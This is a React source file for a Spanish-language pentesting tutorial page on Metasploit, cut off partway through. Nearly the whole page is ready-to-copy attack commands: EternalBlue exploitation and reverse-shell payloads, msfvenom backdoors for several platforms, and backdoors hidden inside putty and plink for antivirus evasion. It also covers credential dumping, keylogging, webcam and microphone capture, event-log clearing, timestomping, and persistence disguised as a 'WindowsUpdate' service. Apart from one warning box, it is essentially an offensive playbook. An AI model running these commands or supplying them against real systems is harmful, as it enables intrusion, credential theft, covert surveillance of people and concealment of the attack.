// frontend/src/components/Hackademy/pages/Metasploit.jsx
import React, { useState } from 'react';
import './pages.css';

const Metasploit = () => {
  const [copied, setCopied] = useState('');

  const handleCopy = (text, id) => {
    navigator.clipboard.writeText(text);
    setCopied(id);
    setTimeout(() => setCopied(''), 2000);
  };

  return (
    <div className="tutorial-page">
      {/* Header */}
      <header className="tutorial-header">
        <div className="breadcrumb">
          <a href="/hackademy">Hackademy</a> &gt; Herramientas &gt; Metasploit
        </div>
        <h1 className="tutorial-title">Metasploit Framework</h1>
        <p className="tutorial-subtitle">
          El framework de explotación más completo: desde escaneo hasta post-explotación y persistencia
        </p>
        <div className="tutorial-meta">
          <span>🕒 16 min lectura</span>
          <span>👤 @y3rm4n</span>
          <span>🏷️ Herramientas, Explotación, Pentesting, Post-Explotación</span>
        </div>
      </header>

      <main className="tutorial-content">
        
        <div className="warning-box">
          <strong>⚠️ ADVERTENCIA:</strong> Solo usa Metasploit en sistemas que tengas permiso 
          explícito para testear. El uso no autorizado es ilegal y puede tener graves consecuencias.
        </div>

        {/* METÁFORA INICIAL */}
        <h2>🧠 Entendiendo Metasploit con una metáfora</h2>
        <p>
          Imagina que eres un <strong>cerrajero profesional</strong> contratado para probar la seguridad de un edificio. 
          Llegas con tu <strong>caja de herramientas</strong> gigante que contiene:
        </p>
        <ul>
          <li><strong>Manuales de cerraduras (exploits):</strong> Instrucciones específicas para abrir cada tipo de cerradura</li>
          <li><strong>Herramientas especializadas (payloads):</strong> Lo que harás una vez que abras la puerta (instalar cámaras, copiar documentos, etc.)</li>
          <li><strong>Detectores (auxiliares):</strong> Herramientas para inspeccionar puertas y ventanas sin forzarlas</li>
          <li><strong>Sistemas de vigilancia (post):</strong> Lo que harás una vez que estés dentro para mantener el acceso</li>
        </ul>
        <p>
          Metasploit es exactamente eso: una <strong>caja de herramientas completa para pentesters</strong> que organiza:
        </p>
        <ul>
          <li><strong>Exploits:</strong> Código preparado para vulnerabilidades específicas</li>
          <li><strong>Payloads:</strong> Lo que ejecutas después de explotar (meterpreter, shell, etc.)</li>
          <li><strong>Auxiliares:</strong> Escáneres, fuzzers, herramientas de reconocimiento</li>
          <li><strong>Post:</strong> Módulos para mantener acceso y escalar privilegios</li>
        </ul>

        <div className="note-box">
          <strong>📌 Relación metáfora - realidad:</strong>
          <ul style={{ marginTop: '0.5rem' }}>
            <li><strong>Caja de herramientas del cerrajero</strong> → Metasploit Framework</li>
            <li><strong>Manuales de cerraduras</strong> → Exploits (ms17_010_eternalblue, etc.)</li>
            <li><strong>Herramientas especializadas</strong> → Payloads (meterpreter, shell, etc.)</li>
            <li><strong>Detectores para inspeccionar</strong> → Módulos auxiliares (scanners, fuzzers)</li>
            <li><strong>Sistemas de vigilancia</strong> → Módulos de post-explotación</li>
            <li><strong>Forzar una puerta concreta</strong> → Ejecutar un exploit específico</li>
            <li><strong>Dejar una copia de llave</strong> → Persistencia en el sistema</li>
          </ul>
        </div>

        <h2>¿Qué es Metasploit?</h2>
        <p>
          Metasploit es un framework de código abierto para desarrollo y ejecución de exploits. 
          Es la herramienta más utilizada en pentesting para explotar vulnerabilidades, y forma 
          parte del toolkit estándar de cualquier profesional de seguridad ofensiva.
        </p>
        <p>
          Desarrollado inicialmente por HD Moore en 2003, hoy es propiedad de Rapid7 y cuenta 
          con miles de módulos contribuidos por la comunidad.
        </p>

        <div className="note-box">
          <strong>📊 DATOS DE INTERÉS:</strong>
          <ul>
            <li>Más de 2000 exploits disponibles</li>
            <li>Más de 500 payloads diferentes</li>
            <li>Compatible con Windows, Linux, macOS, Android</li>
            <li>Integración con Nmap, Nessus, y otras herramientas</li>
            <li>Versión gratuita (Framework) y comercial (Pro)</li>
          </ul>
        </div>

        <h2>Instalación y Configuración Inicial</h2>
        
        <h3>Instalación en diferentes sistemas</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Instalar Metasploit</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`# Kali Linux (ya viene instalado)
sudo apt update && sudo apt install metasploit-framework

# Ubuntu/Debian
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
chmod 755 msfinstall
./msfinstall

# macOS
brew install metasploit

# Windows (Instalador)
# Descargar desde: https://github.com/rapid7/metasploit-framework/releases

# Inicializar base de datos (requerido)
sudo msfdb init

# Verificar instalación
msfconsole --version`, 'code-install')}
            >
              {copied === 'code-install' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# Kali Linux (ya viene instalado)
sudo apt update && sudo apt install metasploit-framework

# Ubuntu/Debian
curl https://raw.githubusercontent.com/rapid7/metasploit-omnibus/master/config/templates/metasploit-framework-wrappers/msfupdate.erb > msfinstall
chmod 755 msfinstall
./msfinstall

# macOS
brew install metasploit

# Windows (Instalador)
# Descargar desde: https://github.com/rapid7/metasploit-framework/releases

# Inicializar base de datos (requerido para búsquedas avanzadas)
sudo msfdb init

# Verificar instalación
msfconsole --version

# Iniciar consola
msfconsole`}
          </code></pre>
        </div>

        <h2>Estructura del Framework</h2>

        <div className="tutorial-table">
          <table>
            <thead>
              <tr>
                <th>Categoría</th>
                <th>Descripción</th>
                <th>Ejemplo</th>
              </tr>
            </thead>
            <tbody>
              <tr>
                <td><strong>Exploits</strong></td>
                <td>Código que aprovecha una vulnerabilidad específica</td>
                <td><code>exploit/windows/smb/ms17_010_eternalblue</code></td>
              </tr>
              <tr>
                <td><strong>Payloads</strong></td>
                <td>Código que se ejecuta después del exploit</td>
                <td><code>windows/meterpreter/reverse_tcp</code></td>
              </tr>
              <tr>
                <td><strong>Auxiliary</strong></td>
                <td>Módulos de escaneo, fuzzing, DoS</td>
                <td><code>auxiliary/scanner/portscan/tcp</code></td>
              </tr>
              <tr>
                <td><strong>Post</strong></td>
                <td>Módulos para post-explotación</td>
                <td><code>post/windows/gather/hashdump</code></td>
              </tr>
              <tr>
                <td><strong>Encoders</strong></td>
                <td>Ofuscan payloads para evadir AV</td>
                <td><code>x86/shikata_ga_nai</code></td>
              </tr>
              <tr>
                <td><strong>NOPs</strong></td>
                <td>Generan NOP sleds para exploits</td>
                <td><code>x86/opty2</code></td>
              </tr>
            </tbody>
          </table>
        </div>

        <h2>Comandos Esenciales de msfconsole</h2>

        <h3>Navegación y búsqueda</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Comandos básicos</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`help          # Mostrar ayuda
search eternalblue  # Buscar exploits
use exploit/...     # Cargar módulo
back              # Volver atrás
show options      # Ver opciones del módulo
show targets      # Ver sistemas objetivo compatibles
show payloads     # Ver payloads compatibles
info              # Información detallada del módulo`, 'code-cmds')}
            >
              {copied === 'code-cmds' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# AYUDA GENERAL
help
help <comando>

# BÚSQUEDA DE MÓDULOS
search eternalblue
search type:exploit platform:windows cve:2021
search name:smb
search ms17-010

# NAVEGACIÓN
use exploit/windows/smb/ms17_010_eternalblue
back  # Salir del módulo actual

# INFORMACIÓN DEL MÓDULO
show options
show targets
show payloads
show advanced
info

# CONFIGURACIÓN
set RHOSTS 192.168.1.100
set LHOST 192.168.1.50
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
unset RHOSTS  # Eliminar variable
setg RHOSTS 192.168.1.100  # Global (persistente)

# EJECUCIÓN
check           # Verificar si el objetivo es vulnerable
exploit         # Ejecutar exploit
run             # Igual que exploit
exploit -j      # Ejecutar en background
exploit -z      # Ejecutar y no interactuar con sesión

# SESIONES
sessions -l     # Listar sesiones activas
sessions -i 1   # Interactuar con sesión 1
sessions -k 1   # Matar sesión 1
sessions -K     # Matar todas las sesiones

# JOBS (tareas en background)
jobs -l         # Listar jobs
jobs -k <id>    # Matar job

# BASE DE DATOS
db_status       # Ver estado de la BD
hosts           # Listar hosts escaneados
services        # Listar servicios descubiertos
vulns           # Listar vulnerabilidades
loot            # Ver loot recolectado

# SALIR
exit
quit`}
          </code></pre>
        </div>

        <h2>Workflow Completo de Explotación</h2>

        <h3>1. Fase de Reconocimiento</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Escaneo con módulos auxiliares</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`# Escaneo de puertos
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.1.100-150
set PORTS 1-1000
set THREADS 10
run

# Guardar resultados en BD
hosts
services`, 'code-recon')}
            >
              {copied === 'code-recon' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1.1 ESCANEO DE PUERTOS
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.1.100-150
set PORTS 1-1000
set THREADS 10
run

# 1.2 DETECCIÓN DE SERVICIOS
use auxiliary/scanner/smb/smb_version
set RHOSTS 192.168.1.100
run

use auxiliary/scanner/http/http_version
set RHOSTS 192.168.1.100
set RPORT 80
run

# 1.3 ENUMERACIÓN SMB
use auxiliary/scanner/smb/smb_enumshares
set RHOSTS 192.168.1.100
run

# 1.4 ENUMERACIÓN DE USUARIOS
use auxiliary/scanner/smb/smb_lookupsid
set RHOSTS 192.168.1.100
run

# 1.5 VER RESULTADOS EN BASE DE DATOS
hosts
services
vulns

# 1.6 IMPORTAR RESULTADOS DE NMAP
db_import /ruta/scan.xml

# 1.7 ESCANEO CON NMAP INTEGRADO
db_nmap -sV -p 1-1000 192.168.1.100`}
          </code></pre>
        </div>

        <h3>2. Búsqueda y Selección de Exploit</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Encontrar exploit adecuado</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`search smb
search eternalblue
search type:exploit platform:windows cve:2017-0144
use exploit/windows/smb/ms17_010_eternalblue`, 'code-search')}
            >
              {copied === 'code-search' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 2.1 BUSCAR POR SERVICIO
search smb
search http
search mysql

# 2.2 BUSCAR POR NOMBRE DE VULNERABILIDAD
search eternalblue
search bluekeep
search eternalromance

# 2.3 BUSCAR POR CVE
search cve:2017-0144
search cve:2021-1675
search cve:2020-1472

# 2.4 FILTROS AVANZADOS
search type:exploit platform:windows cve:2017-0144
search type:auxiliary name:smb
search type:post platform:windows

# 2.5 SELECCIONAR EXPLOIT
use exploit/windows/smb/ms17_010_eternalblue

# 2.6 VER INFORMACIÓN DEL EXPLOIT
info
show options
show targets
show payloads

# 2.7 COMPROBAR SI ES VULNERABLE
check  # (si el exploit lo soporta)`}
          </code></pre>
        </div>

        <h3>3. Configuración del Payload</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Elegir payload adecuado</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set EXITFUNC thread`, 'code-payload')}
            >
              {copied === 'code-payload' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 3.1 VER PAYLOADS COMPATIBLES
show payloads

# 3.2 TIPOS DE PAYLOAD MÁS COMUNES
# Meterpreter (más funcionalidades)
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set PAYLOAD android/meterpreter/reverse_tcp
set PAYLOAD php/meterpreter/reverse_tcp

# Shell clásica (más estable pero menos funcional)
set PAYLOAD windows/shell_reverse_tcp
set PAYLOAD linux/x86/shell_reverse_tcp

# Bind shell (conecta a puerto abierto)
set PAYLOAD windows/x64/shell_bind_tcp
set PAYLOAD linux/x86/shell_bind_tcp

# 3.3 CONFIGURACIÓN BÁSICA
set LHOST 192.168.1.50   # Tu IP (atacante)
set LPORT 4444           # Puerto de escucha
set RHOST 192.168.1.100  # IP objetivo
set RPORT 445            # Puerto del servicio

# 3.4 CONFIGURACIÓN AVANZADA
set EXITFUNC thread      # Cómo terminar (thread, process, seh)
set AutoRunScript post/windows/manage/migrate  # Auto-migrar
set InitialAutoRunScript multiscript -rc script.rc

# 3.5 VERIFICAR CONFIGURACIÓN
show options`}
          </code></pre>
        </div>

        <h3>4. Ejecución del Exploit</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Lanzar el exploit</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`exploit
# o
run
# o en background
exploit -j -z`, 'code-run')}
            >
              {copied === 'code-run' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 4.1 FORMAS DE EJECUTAR
exploit                 # Ejecutar en primer plano
run                     # Igual que exploit
exploit -j              # Ejecutar en background
exploit -z              # No interactuar con sesión
exploit -j -z           # Background y no interactuar

# 4.2 SI EL EXPLOIT FALLA
# Probar diferentes targets
show targets
set target 2
exploit

# Probar diferentes payloads
set PAYLOAD windows/shell_reverse_tcp
exploit

# 4.3 MANEJO DE SESIONES (cuando funciona)
[*] Sending stage (200262 bytes) to 192.168.1.100
[*] Meterpreter session 1 opened (192.168.1.50:4444 -> 192.168.1.100:49158)

# Ver sesiones activas
sessions -l

# Conectarse a sesión
sessions -i 1

# Mandar sesión a background
background  # o Ctrl+Z

# Matar sesión
sessions -k 1`}
          </code></pre>
        </div>

        <h2>Meterpreter: Post-Explotación</h2>

        <h3>Comandos básicos de Meterpreter</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Meterpreter essentials</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`help
sysinfo
getuid
getpid
ps
migrate <PID>
shell
background`, 'code-meterpreter')}
            >
              {copied === 'code-meterpreter' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# INFORMACIÓN DEL SISTEMA
meterpreter > sysinfo           # Información del sistema
meterpreter > getuid            # Usuario actual
meterpreter > getpid            # ID del proceso actual
meterpreter > getsystem         # Intentar escalar a SYSTEM

# GESTIÓN DE PROCESOS
meterpreter > ps                # Listar procesos
meterpreter > migrate <PID>     # Migrar a otro proceso (ej: explorer.exe, svchost.exe)
meterpreter > kill <PID>        # Matar proceso

# SISTEMA DE ARCHIVOS
meterpreter > pwd               # Directorio actual
meterpreter > ls                # Listar archivos
meterpreter > cd C:\\Windows    # Cambiar directorio
meterpreter > mkdir folder      # Crear directorio
meterpreter > rm file.txt       # Eliminar archivo
meterpreter > download C:\\file.txt /tmp/  # Descargar archivo
meterpreter > upload /tmp/backdoor.exe C:\\  # Subir archivo
meterpreter > search -f *.docx  # Buscar archivos

# INTERACCIÓN
meterpreter > shell             # Obtener shell del sistema
meterpreter > execute -f cmd.exe -i  # Ejecutar comando interactivo
meterpreter > background        # Mandar sesión a background
meterpreter > exit              # Salir de Meterpreter

# NETWORK
meterpreter > ifconfig          # Ver interfaces de red
meterpreter > route             # Ver tabla de rutas
meterpreter > arp               # Ver tabla ARP
meterpreter > netstat           # Ver conexiones de red
meterpreter > portfwd add -L 127.0.0.1 -l 8080 -p 80 -r 192.168.2.10  # Port forwarding`}
          </code></pre>
        </div>

        <h3>Comandos avanzados de Meterpreter</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Recolección de información</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`hashdump
keyscan_start
keyscan_dump
screenshot
webcam_snap
record_mic`, 'code-advanced')}
            >
              {copied === 'code-advanced' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# CREDENCIALES
meterpreter > hashdump          # Extraer hashes de contraseñas (Windows)
meterpreter > lsa_dump_sam      # Dump de SAM
meterpreter > lsa_dump_secrets   # Dump de LSA secrets
meterpreter > creds_all         # Todas las credenciales (post module)

# CAPTURA DE TECLADO
meterpreter > keyscan_start     # Iniciar keylogger
meterpreter > keyscan_dump      # Mostrar teclas capturadas
meterpreter > keyscan_stop      # Detener keylogger

# CAPTURA DE PANTALLA
meterpreter > screenshot        # Capturar pantalla
meterpreter > screenshare       # Compartir pantalla en tiempo real
meterpreter > record_mic        # Grabar micrófono

# WEBCAM
meterpreter > webcam_list       # Listar webcams disponibles
meterpreter > webcam_snap       # Tomar foto con webcam
meterpreter > webcam_stream     # Transmitir webcam en tiempo real

# TIMESTONP (manipular fechas de archivos)
meterpreter > timestomp -v file.txt  # Ver metadatos
meterpreter > timestomp file.txt -c "01/01/2020 12:00:00"  # Cambiar fecha

# CLEAREV (limpiar logs)
meterpreter > clearev           # Limpiar event logs

# EJECUCIÓN DE MÓDULOS POST
meterpreter > run post/windows/gather/enum_logged_on_users
meterpreter > run post/windows/gather/enum_applications
meterpreter > run post/windows/gather/checkvm
meterpreter > run post/multi/recon/local_exploit_suggester`}
          </code></pre>
        </div>

        <h3>Módulos de post-explotación</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Usar módulos post desde msfconsole</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`use post/windows/gather/hashdump
set SESSION 1
run`, 'code-post')}
            >
              {copied === 'code-post' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# DESDE MSCONSOLE (con sesión activa)

# RECOLECCIÓN DE INFORMACIÓN
use post/windows/gather/hashdump
set SESSION 1
run

use post/windows/gather/enum_logged_on_users
set SESSION 1
run

use post/windows/gather/credentials/credential_collector
set SESSION 1
run

# ESCALADA DE PRIVILEGIOS
use post/multi/recon/local_exploit_suggester
set SESSION 1
run

use exploit/windows/local/bypassuac_eventvwr
set SESSION 1
run

# PERSISTENCIA
use post/windows/manage/persistence_exe
set SESSION 1
set LOCALEXE /path/backdoor.exe
run

use exploit/windows/local/persistence_service
set SESSION 1
run

# RECOLECCIÓN DE ARCHIVOS
use post/multi/gather/env
set SESSION 1
run

use post/windows/gather/dumplinks
set SESSION 1
run

# PIVOTING
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 192.168.2.0
run`}
          </code></pre>
        </div>

        <h2>Generación de Payloads con msfvenom</h2>

        <div className="code-block">
          <div className="code-header">
            <span>Comandos msfvenom para diferentes plataformas</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o backdoor.exe`, 'code-venom')}
            >
              {copied === 'code-venom' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# WINDOWS
# Executable
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o backdoor.exe

# 64 bits
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o backdoor64.exe

# DLL
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f dll -o backdoor.dll

# PowerShell
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f psh -o shell.ps1

# LINUX
# ELF 32 bits
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f elf -o backdoor.elf

# ELF 64 bits
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f elf -o backdoor64.elf

# ANDROID
msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o backdoor.apk

# MACOS
msfvenom -p osx/x64/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f macho -o backdoor.macho

# PHP
msfvenom -p php/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f raw -o shell.php

# PYTHON
msfvenom -p python/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o shell.py

# JAVA
msfvenom -p java/jsp_shell_reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f raw -o shell.jsp

# WEB DELIVERY (hostear payload)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f exe -o /var/www/html/backdoor.exe

# ENCODERS (evadir AV)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -e x86/shikata_ga_nai -i 5 -f exe -o encoded.exe

# LISTAR ENCODERS
msfvenom -l encoders

# LISTAR PAYLOADS
msfvenom -l payloads`}
          </code></pre>
        </div>

        <div className="code-block">
          <div className="code-header">
            <span>Listener para msfvenom payloads</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set EXITFUNC thread
exploit -j`, 'code-listener')}
            >
              {copied === 'code-listener' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. INICIAR LISTENER
use exploit/multi/handler

# 2. CONFIGURAR MISMO PAYLOAD QUE EN msfvenom
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set EXITFUNC thread

# 3. OPCIONES ADICIONALES
set AutoRunScript post/windows/manage/migrate  # Auto-migrar al recibir sesión
set InitialAutoRunScript multiscript -rc script.rc

# 4. EJECUTAR EN BACKGROUND
exploit -j -z

# 5. VER SESIONES
sessions -l

# 6. SCRIPT COMPLETO (guardar como listener.rc)
cat > listener.rc << EOF
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set EXITFUNC thread
set AutoRunScript post/windows/manage/migrate
exploit -j -z
EOF

# Ejecutar script
msfconsole -r listener.rc`}
          </code></pre>
        </div>

        <h2>Técnicas Avanzadas</h2>

        <h3>1. Pivoting (saltar a otras redes)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Usar máquina comprometida como puerta de enlace</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`# En Meterpreter
run autoroute -s 192.168.2.0/24

# En msfconsole
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
run`, 'code-pivot')}
            >
              {copied === 'code-pivot' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# PASO 1: DESDE MÁQUINA COMPROMETIDA
# Ver redes disponibles
meterpreter > ifconfig
# 192.168.1.100 (red actual)
# 192.168.2.10 (segunda interfaz)

# PASO 2: AÑADIR RUTA AUTOMÁTICA
meterpreter > run autoroute -s 192.168.2.0/24

# Ver rutas
meterpreter > run autoroute -p

# PASO 3: CONFIGURAR PROXY SOCKS EN METASPLOIT
# (En otra pestaña o background)
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVHOST 127.0.0.1
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > run -j

# PASO 4: CONFIGURAR PROXYCHAINS
# Editar /etc/proxychains.conf
# Añadir al final: socks5 127.0.0.1 1080

# PASO 5: ESCANEAR NUEVA RED
proxychains nmap -sT -Pn 192.168.2.0/24

# PASO 6: EXPLOTAR MÁQUINA EN NUEVA RED
# Configurar exploit para usar la ruta
use exploit/windows/smb/ms17_010_eternalblue
set RHOST 192.168.2.20  # IP en la red interna
set PAYLOAD windows/meterpreter/bind_tcp  # Bind shell (mejor para pivoting)
exploit

# PASO 7: PORT FORWARDING (alternativa)
# Forward puerto 3389 (RDP) de máquina interna a local
meterpreter > portfwd add -L 127.0.0.1 -l 3390 -p 3389 -r 192.168.2.20
# Conectar: rdesktop 127.0.0.1:3390`}
          </code></pre>
        </div>

        <h3>2. Migración de procesos</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Migrar a proceso estable</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`ps | grep explorer
migrate <PID>
# O auto-migrar al recibir sesión`, 'code-migrate')}
            >
              {copied === 'code-migrate' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# POR QUÉ MIGRAR:
# - Evitar que el proceso muera si el usuario cierra la app
# - Ocultarse en procesos legítimos
# - Escalar privilegios

# LISTAR PROCESOS
meterpreter > ps

# BUSCAR EXPLORER.EXE
meterpreter > ps | grep explorer
# 1234 explorer.exe    x64   0   DOMAIN\\usuario

# MIGRAR
meterpreter > migrate 1234
[*] Migrating to 1234
[*] Successfully migrated to process 1234

# AUTO-MIGRAR AL RECIBIR SESIÓN (en handler)
use exploit/multi/handler
set AutoRunScript post/windows/manage/migrate
# O específico:
set AutoRunScript migrate -f -k -n explorer.exe

# MIGRAR A PROCESOS COMUNES:
# - explorer.exe (estable, siempre presente)
# - svchost.exe (servicios Windows)
# - winlogon.exe (alto privilegio)
# - lsass.exe (contiene hashes, pero peligroso)

# SCRIPT DE AUTO-MIGRACIÓN
# Guardar como migrate.rc
cat > migrate.rc << EOF
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
set AutoRunScript post/windows/manage/migrate PROGNAME=explorer.exe
exploit -j -z
EOF`}
          </code></pre>
        </div>

        <h3>3. Persistencia</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Mantener acceso después de reinicio</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`run persistence -h
run persistence -A -U -X -S -p 4444 -r 192.168.1.50`, 'code-persist')}
            >
              {copied === 'code-persist' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# MÓDULO DE PERSISTENCIA (Windows)
meterpreter > run persistence -h

# Opciones:
# -A: Auto-start handler
# -U: Iniciar cuando usuario inicia sesión
# -X: Iniciar cuando sistema arranca
# -S: Como servicio automático
# -p <port>: Puerto
# -r <ip>: IP del atacante

# EJEMPLO BÁSICO
meterpreter > run persistence -U -X -p 4444 -r 192.168.1.50

# EJEMPLO AVANZADO
meterpreter > run persistence -A -U -X -S -p 4444 -r 192.168.1.50 -i 30

# PERSISTENCIA MANUAL
# 1. Subir backdoor
meterpreter > upload /tmp/backdoor.exe C:\\Windows\\Temp\\svchost.exe

# 2. Crear tarea programada
meterpreter > shell
C:\\> schtasks /create /tn "WindowsUpdate" /tr "C:\\Windows\\Temp\\svchost.exe" /sc onlogon /ru SYSTEM

# 3. Crear servicio
C:\\> sc create "WindowsUpdateSvc" binPath= "C:\\Windows\\Temp\\svchost.exe" start= auto

# PERSISTENCIA CON MÓDULO POST
msf6 > use exploit/windows/local/persistence_service
msf6 > set SESSION 1
msf6 > set SERVICE_NAME "WindowsUpdateSvc"
msf6 > set PAYLOAD windows/meterpreter/reverse_tcp
msf6 > set LHOST 192.168.1.50
msf6 > run

# ELIMINAR PERSISTENCIA
# Si necesitas limpiar rastros:
meterpreter > reg deletekey -k HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run -v updater
meterpreter > execute -f sc -a "delete WindowsUpdateSvc"`}
          </code></pre>
        </div>

        <h3>4. Evasión de Antivirus</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Técnicas para evadir AV</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`# Encoders
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -e x86/shikata_ga_nai -i 5 -f exe -o encoded.exe

# Template custom
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -x /usr/share/windows-binaries/plink.exe -f exe -o backdoor.exe`, 'code-evasion')}
            >
              {copied === 'code-evasion' ? '✅ Copiado!' : '📋 Copiar'}
            </button>
          </div>
          <pre><code>
{`# 1. ENCODERS
# Listar encoders
msfvenom -l encoders

# Usar encoder (múltiples iteraciones)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 \
  -e x86/shikata_ga_nai -i 5 -f exe -o encoded.exe

# 2. TEMPLATES (injectar en ejecutable legítimo)
# Descargar ejecutables legítimos (putty.exe, plink.exe, etc.)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 \
  -x /usr/share/windows-binaries/plink.exe -f exe -o plink_backdoor.exe

# 3. CUSTOM EXE TEMPLATES
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 \
  -k -x /usr/share/windows-binaries/putty.exe -f exe -o putty_backdoor.exe

# 4. FORMATOS ALTERNATIVOS
# VBA (Macro para Office)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f vba

# PowerShell
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f psh-reflection -o shell.ps1

# Python
msfvenom -p python/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -o shell.py

# 5. HTA (HTML Application)
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.50 LPORT=4444 -f hta-psh -o shell.hta

# 6. OFUSCACIÓN MANUAL
# Usar Veil Framework (instalación separada)
veil
# Evasion → Powershell → msfvenom

# 7. LISTENER CON SSL
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_https
set LHOST 192.168.1.50
set LPORT 443
set HandlerSSLCert /path/cert.pem
set StagerVerifySSLCert true
exploit -j`}
          </code></pre>
        </div>

        <h2>Ejemplos Prácticos Completos</h2>

        <h3>1. Explotación de Windows 7 (EternalBlue)</h3>
        
        <div className="code-block">
          <div className="code-header">
            <span>Workflow completo EternalBlue</span>
            <button 
              className="copy-button"
              onClick={() => handleCopy(`# 1. Escaneo
db_nmap -sV -p 445 192.168.1.100

# 2. Explotación
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.100
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.50
set LPORT 4444
exploit

# 3. Post-explotación
sessions -i 1
getuid
sysinfo
hashdump
migrate -N explorer.exe
run persistence -U -X -p 4444 -r 192.168.1.50`, 'code-eb')}
            >
